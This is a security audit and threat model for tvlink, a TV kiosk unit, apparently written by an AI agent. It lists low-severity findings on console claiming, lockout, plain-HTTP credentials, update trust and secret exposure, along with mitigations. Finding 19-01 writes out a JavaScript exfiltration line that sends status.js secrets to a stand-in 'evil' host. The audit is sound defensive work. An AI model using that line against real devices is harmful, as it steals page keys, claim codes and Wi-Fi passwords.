# 19. Security policy and threat model

Audit date: 2026-12-08, branch claude/kind-cerf-q7d7v7

## Scope

Review SECURITY.md (reporting channel, supported versions, response expectations) and produce a concise threat model
for a tvlink unit: assets (unit root, Wi-Fi credentials, tunnel token, displayed content, TV), actors (LAN attacker,
attacker controlling the displayed web page, physical access to SD/USB, network MITM, compromised fleet server,
compromised GitHub), trust boundaries, and for each the existing mitigations in code and the residual gaps. Findings
are gaps not adequately mitigated.

## Summary

| Severity | Count |
|----------|-------|
| High     | 0     |
| Medium   | 0     |
| Low      | 8     |
| Info     | 1     |

Key takeaways:

1. Console access (password, session or API token) is root-equivalent through `/api/update`, so every weakness in
   reaching the console (plain HTTP on the LAN, an unclaimed unit with no claim time limit) is a root path.
2. Local content (`index.html` from USB or CONTENT_URL) runs at `file://` and can read `/run/tvlink/status.js`, which
   holds the BOARD_URL page key, the claim code and the hotspot password.
3. SECURITY.md has no supported-version or response policy, and fixes on `main` never reach deployed units on their
   own; install and update trust GitHub HTTPS with no signature.

## Findings

| ID    | Severity | Title | Location |
|-------|----------|-------|----------|
| 19-01 | Low  | Local content index.html can read status.js secrets (page key, claim code, hotspot password) | splash.html:114,130,161; tvlink-content:68; tvlink:209-233 |
| 19-02 | Low  | Unclaimed console stays claimable by anyone who sees the TV and reaches port 80, no time limit | tvlink-console:691-718,1001-1006; splash.html:98-101 |
| 19-03 | Low  | Global login/claim limit lets remote clients lock the owner out | tvlink-console:53,198-217,1046-1050,1072-1078 |
| 19-04 | Low  | Root-equivalent console credentials travel over plain HTTP on the LAN | tvlink-console:47-48,937-939; docs/console.md:59-61 |
| 19-05 | Low  | SECURITY.md has no supported-version or response policy; fixes do not reach units | SECURITY.md:1-6; install.sh:21-26; tvlink:828-848 |
| 19-06 | Low  | Install and update trust GitHub HTTPS alone; update SHA-256 proves consistency only | get.sh:11,33-45; tvlink:833-848; tvlink-console:1257-1272 |
| 19-07 | Low  | Wi-Fi PSKs stored in plaintext on the world-readable FAT boot partition | tvlink:12,439-458,958-965; install.sh:61 |
| 19-08 | Low  | BOARD_URL accepts plain http (MITM can replace content and read page key) | tvlink:120-121,913-914 |
| 19-09 | Info | Threat model for a tvlink unit | SECURITY.md, docs/design.md:44-212, all programs |

## 19-01 Local content index.html can read status.js secrets (Low)

**Location:** splash.html:114,130,161; tvlink-content:41,68; tvlink:209-221; tvlink:225-233

**Evidence:** tvlink-content accepts `index.html` from the manifest (`name.lower() == "index.html"`, tvlink-content:68);
USB content takes any file under `/run/tvlink-usb/tvlink` (`content()`, tvlink:225-233). The splash
(`file:///usr/share/tvlink/splash.html`) shows it in an `<iframe>` with no sandbox via `el.src = fileUrl(f)`
(splash.html:114,130,161). The splash itself loads `<script src="/run/tvlink/status.js">` (splash.html:73,180-185),
proving file-to-file script loads work. A content page can define `window.tvlink = s => new Image().src =
'https://evil/?'+encodeURIComponent(JSON.stringify(s))` and append `<script src="file:///run/tvlink/status.js">`.
`put_status` writes the full BOARD_URL with key, the claim code and `hotspot:{ssid,password,url}` there
(tvlink:215-219). Chromium starts with no file-access hardening (tvlink:322-324) and the managed policy does not block
`file://` (install.sh:86). The isolated-world protection (docs/design.md:51-54) only covers the badge on http pages.

**Impact:** Whoever controls the CONTENT_URL host or manifest, or plugs in a USB stick (USB_CONTENT=1), can exfiltrate
the page key and, on an unclaimed unit, the claim code (which plus console reach gives root via `/api/update`).

**Recommendation:** Keep secrets out of the file local content can load (separate agent-only file, injected over
CDP), or separate splash and content directories and sandbox the iframe (`sandbox="allow-scripts"` plus CSP), or stop
accepting index.html from USB and synced content.

**Verification:** 2/2 upheld (lowered from medium): mechanism confirmed; off by default, USB attacker already sees
claim code and hotspot password on screen, so the real gain is the page key for a hostile CONTENT_URL host.

## 19-02 Unclaimed console stays claimable with no time limit (Low)

**Location:** tvlink-console:691-718,1001-1006; tvlink:209-219; splash.html:98-101; tvlink-agent:384-386;
tvlink-hotspot:96-114

**Evidence:** `claim_code()` creates a code at every console start (tvlink-console:691-699, file 0644 in /run);
nothing expires it. With no password every request redirects to `/claim` (1003-1006). `put_status` copies the code into
status.js (tvlink:211,218) and the splash shows "Console: http://NAME.local Code: XXX-XXX" on every outage state
(splash.html:98-101); identify overlays it (tvlink-agent:384-386). A unit configured via get.sh with BOARD_URL in
tvlink.conf works without ever being claimed. The console listens on all interfaces including the hotspot
(tvlink-console:48).

**Impact:** A visitor on a guest or shared LAN (or in Wi-Fi range with HOTSPOT=1) reads the code off a public TV,
claims the console and gets root via `/api/update`. Rate limiting does not help.

**Recommendation:** Limit the claim window (N minutes after boot or after `sudo tvlink console claim`), show the code
only on identify, warn in doctor and the splash when unclaimed, optionally refuse claims from the hotspot subnet.

**Verification:** 2/2 upheld (lowered from medium): no expiry confirmed; claiming is a documented setup step and the
design accepts that seeing the TV grants the claim, so exposure needs operator deviation.

## 19-03 Global login/claim limit allows owner lockout (Low)

**Location:** tvlink-console:53,198-217,1046-1050,1072-1078

**Evidence:** `Limiter.blocked` returns True when `len(self._recent("*", now)) >= 4 * self.tries` (20 failures from
all clients in 300 s, tvlink-console:211). `login_page` and `claim_page` check it before testing credentials.
Reproduced: after 20 failures from 20 IPs at t=100, a new IP is blocked until t=400. CSRF tokens are free from
GET /login. No Host header check, so DNS rebinding from a LAN browser can also drive it.

**Impact:** Anyone reaching the console (LAN, hotspot, tunnel without Access) can keep the operator from logging in or
claiming indefinitely. API tokens still work.

**Recommendation:** Per-IP exponential back-off; keep the global cap as a delay (CPU brake), not a refusal. Validate
Host against hostname, .local, IPs and tunnel hostname.

**Verification:** 1/1 upheld: confirmed; needs at least 4 rotating source addresses (per-IP block stops one client
after 5), still a low bar.

## 19-04 Console credentials over plain HTTP on the LAN (Low)

**Location:** tvlink-console:47-48,937-939,1066-1080; docs/console.md:59-61

**Evidence:** The console serves HTTP on `[::]:80` (tvlink-console:47-48). Login password, session cookie (Secure only
behind an https proxy, 937-939) and Bearer tokens cross the LAN in clear. Any of them reaches root via `/api/update`
(413-415,1428) and `tvlink update`. Documented as accepted in docs/console.md:59-61.

**Impact:** A sniffer or ARP/Wi-Fi MITM on the LAN or hotspot captures a credential while an admin uses the console,
then installs arbitrary code as root.

**Recommendation:** Offer HTTPS on the LAN (self-signed, pinned at claim), or make LAN access read-only and require the
tunnel for update, settings and token creation. At minimum warn on the login page when not on https.

**Verification:** 1/1 upheld: confirmed, no TLS anywhere; some cited lines off but substance holds; documented risk.

## 19-05 SECURITY.md lacks version and response policy; fixes do not reach units (Low)

**Location:** SECURITY.md:1-6; install.sh:21-26; tvlink:828-848; get.sh:3-4

**Evidence:** SECURITY.md has a GitHub private-report channel, "Fixes go to main" and a redaction note only: no
acknowledgement or fix timeline, no advisory practice, no fallback contact, no supported versions. VERSION=0.1.0 never
changes (tvlink:11), no tags or releases. Units auto-update only apt packages (install.sh:21-26); tvlink code changes
only on manual get.sh or `tvlink update URL SHA`. No channel notifies operators of security fixes.

**Impact:** A fixed vulnerability stays exploitable on deployed units until each operator updates by chance.
Reporters have no expectations.

**Recommendation:** State that only latest `main` is supported, give response targets (for example acknowledge
within 7 days), publish GitHub Security Advisories, tell operators to watch them, consider an "update available"
indicator in console or doctor.

**Verification:** 1/1 upheld: every claim checked; process gap, manual update is a documented choice.

## 19-06 Install and update trust GitHub HTTPS alone (Low)

**Location:** get.sh:11,33-45; tvlink:833-848; tvlink-console:1257-1272

**Evidence:** get.sh installs the mutable `main` archive by default and runs its install.sh as root without signature
check. `tvlink update` verifies an operator-supplied SHA-256 that the console tells them to compute with
`curl -sL URL | shasum -a 256` (tvlink-console:1266-1267), from the same source. docs/design.md:147-149 accepts
"HTTPS from GitHub is the trust".

**Impact:** A compromised maintainer account, repo or archive gives root on every unit installed or updated
afterwards; the checksum does not detect it.

**Recommendation:** Publish signed tags or checksums (minisign or Sigstore with a key pinned in get.sh and tvlink),
default get.sh to the latest signed release, and verify signatures in `tvlink update`.

**Verification:** 1/1 upheld: confirmed; accepted design trade-off, supply-chain hardening gap.

## 19-07 Wi-Fi PSKs in plaintext on the FAT boot partition (Low)

**Location:** tvlink:12,439-458,958-965; install.sh:61

**Evidence:** `tvlink set WIFI1_PSK=...` writes `KEY='value'` into `/boot/firmware/tvlink.conf` (tvlink:12,958-965);
only TUNNEL_TOKEN is diverted. The file is installed 0644 (install.sh:61) on vfat with mount-wide permissions. NM
keyfiles in /run are root-only (umask 077), but the conf copy is readable by kiosk and console users.

**Impact:** SD card removal or a kiosk-user compromise (browser exploit) yields the site Wi-Fi passwords.

**Recommendation:** Document as accepted risk, or keep PSKs root-only on the root partition like TUNNEL_TOKEN, or mount
/boot/firmware with `fmask=0077`.

**Verification:** 1/1 upheld: confirmed; SD theft adds little (rootfs unencrypted), local kiosk/console readability
is the real gap.

## 19-08 BOARD_URL accepts plain http (Low)

**Location:** tvlink:120-121,913-914

**Evidence:** `check_conf` and `set_conf` accept `^https?://` for BOARD_URL (tvlink:129-130,913). The kiosk runs
`location.replace(s.url)` (splash.html:189) and the agent only checks the `http` prefix (tvlink-agent:403). CONTENT_URL
is https-only (tvlink:145,927). docs/configuration.md:20 gives no warning.

**Impact:** With an http board, anyone on the path can inject content onto a public display and read the page key.

**Recommendation:** Require https, or warn in set, doctor and console on http with explicit opt-in for LAN boards.

**Verification:** 1/1 upheld: confirmed; needs operator to choose an http board and attacker on path.

## 19-09 Threat model for a tvlink unit (Info)

**Location:** SECURITY.md:1-6, docs/design.md:44-212, tvlink-console, tvlink, tvlink-agent, tvlink-content,
tvlink-hotspot, install.sh, get.sh

**Evidence:**

Assets:

- A1 Root on the unit. Console login or any API token is root-equivalent: POST `/api/update` runs
  `sudo tvlink update URL SHA` (tvlink-console:413-415,1428; sudoers `tvlink update *`), which runs any https
  archive's install.sh as root (tvlink:828-848).
- A2 Wi-Fi PSKs: plaintext in `/boot/firmware/tvlink.conf` (FAT, 644, install.sh:61); NM keyfiles root-only in /run
  (tvlink:442-458).
- A3 Tunnel token: root-only `/etc/tvlink/tunnel-token`, passed by LoadCredential to a DynamicUser cloudflared
  (tvlink:624-637).
- A4 Console password hash (PBKDF2 600k) and API token SHA-256s in `/var/lib/tvlink-console` (0700).
- A5 Displayed content and the BOARD_URL page key (a secret per SECURITY.md), in tvlink.conf and status.js.
- A6 The TV: CEC/IR/HDMI power.
- A7 Claim code (`/run/tvlink-console/claim`, 0644) and hotspot password (`/run/tvlink-hotspot/state`, 0644).
- A8 Fleet server: every unit's API token plus the Access service token (units.json).

Trust boundaries:

- B1 LAN/hotspot to console on `[::]:80`, plain HTTP (tvlink-console:47-48).
- B2 Internet to Cloudflare (optional Access) to cloudflared to localhost:80.
- B3 Board web page (untrusted origin) to Chromium renderer (kiosk user) to /run/tvlink.
- B4 Local content (SD, USB, CONTENT_URL) to `file://` iframe in the splash.
- B5 kiosk user to root via request files and files root reads (runuser for ask/lastgood/screenshot,
  tvlink:739-753,866-875).
- B6 console user to root via sudoers whitelist and `systemd-run` re-exec (tvlink:94-96).
- B7 GitHub to get.sh / `tvlink update` to root.
- B8 Fleet server to unit API (Bearer plus CF Access headers).
- B9 Physical: SD card, USB ports, HDMI/CEC, line of sight to the TV.

Actors, mitigations and residual gaps:

- LAN attacker. Mitigated: claim code before a password exists; PBKDF2; login lock and rate limit; CSRF on all
  changes; SameSite=Strict HttpOnly cookie; strict CSP and nosniff; sudo whitelist with secrets on stdin and no shell;
  Cf-Connecting-IP trusted only from loopback. Residual: plain-HTTP credentials (19-04), global lockout (19-03),
  unclaimed unit claimable by anyone seeing the TV (19-02), no Host check (rebinding reaches only login/claim).
- Attacker controlling the displayed page. Mitigated: Chromium sandbox; DevTools protocol on a pipe, not a port
  (tvlink-agent:236-253); badge and identify in an isolated world with closed shadow root; managed policy blocks
  devtools/chrome:// pages, downloads and file dialogs (install.sh:86); kiosk home root-owned in RAM, polkit NO,
  cron.deny; page cannot load `file://`. Residual: a renderer escape reaches the kiosk user, which can read the claim
  code, hotspot state, status.js (page key) and tvlink.conf (PSKs); page can force recovery loops (display DoS).
- Local-content author (USB with USB_CONTENT=1, or CONTENT_URL server). Mitigated: USB mounted ro,nosuid,nodev,noexec
  only with a tvlink folder; sync https-only with size and sha256 checks and atomic swap; content service sandboxed
  without capabilities. Residual: index.html at `file://` reads status.js secrets (19-01).
- Physical access to SD/USB. Unmitigated by design: no disk encryption, so the card gives root, PSKs and the tunnel
  token (revoke the tunnel per docs/cloudflare.md). A USB stick can replace fallback content. Keyboard limited by
  policy and cage.
- Network MITM. Mitigated: CONTENT_URL https-only including redirects (tvlink-content:47-56); get.sh uses
  `--proto =https --proto-redir =https`; cloudflared from a signed apt repo; update checks sha256. Residual: http
  BOARD_URL allowed (19-08); console plain HTTP (19-04); fleet to http:// units sends tokens in clear (documented).
- Compromised fleet server. Holds unscoped, non-expiring tokens able to call `/api/update`, so root on every unit
  (documented in docs/fleet.md). Fleet side hardened: no redirects (tvlink-console:430-435), typed answers, escaped
  output, loopback bind.
- Compromised GitHub. get.sh installs mutable `main` unsigned; update SHA-256 is computed from the same URL, so it
  proves consistency not authenticity (19-06). Units do not auto-pull tvlink code, limiting blast radius to new
  installs and manual updates. CI pins actions/checkout by SHA, `permissions: contents: read`,
  `persist-credentials: false`.
- Hotspot (HOTSPOT=1, off by default). WPA2 with a random 59-bit password per offline spell, shown only on the TV and
  to logged-in users. Residual: anyone seeing the TV can join; a nearby attacker can force it with deauth for
  HOTSPOT_MIN.

SECURITY.md: names a private channel (GitHub private vulnerability reporting) and asks reporters to redact page keys;
no supported-versions statement beyond "Fixes go to main", no response or disclosure timeline, no fallback contact,
nothing on how fixes reach units (19-05).

**Impact:** Reference model for the other findings; records accepted risks (physical access = root, console = root,
fleet = fleet root, GitHub HTTPS as root of trust).

**Recommendation:** Add a short threat-model section to SECURITY.md or docs/design.md stating these boundaries and
accepted risks so reporters and operators know what is in scope.

**Verification:** 1/1 upheld: main factual claims spot-checked against code and hold.

## Rejected during verification

None.

## Coverage

Read in full: SECURITY.md, CONTRIBUTING.md, tvlink-console (auth, sessions, limiter, claim, pages, API, fleet remote,
server), tvlink (conf parsing, status/put_status, kiosk/browser, ask/screenshot/lastgood, set_conf validation, update,
tunnel, usb, net, console claim/reset), tvlink-agent (CDP pipe, isolated-world overlay, request handling, recovery),
tvlink-content, tvlink-hotspot, splash.html, install.sh, get.sh, all systemd units, sudoers, udev rule,
.github/workflows/checks.yml, docs/console.md, docs/design.md decisions, docs/cloudflare.md, docs/fleet.md security.
tvlink-power surveyed for file and process handling only (root-only override file; no external input path).

Commands run: built-in tests `python3 tvlink-{console,content,agent,hotspot,power} test` all printed ok; a scratch
script loading tvlink-console showed the global Limiter locks a new client out for the full 300 s after 20 failures
from distinct IPs.

Not verifiable here: live Chromium behaviour (file:// iframe loading `file:///run/tvlink/status.js` is inferred from
the splash's own reliance on the same load), whether GitHub private vulnerability reporting is enabled on the repo,
vfat mount options on a real Pi, and whether Cloudflare Access forwards CF-Access-Client-* headers to the origin. No
repo files were modified.
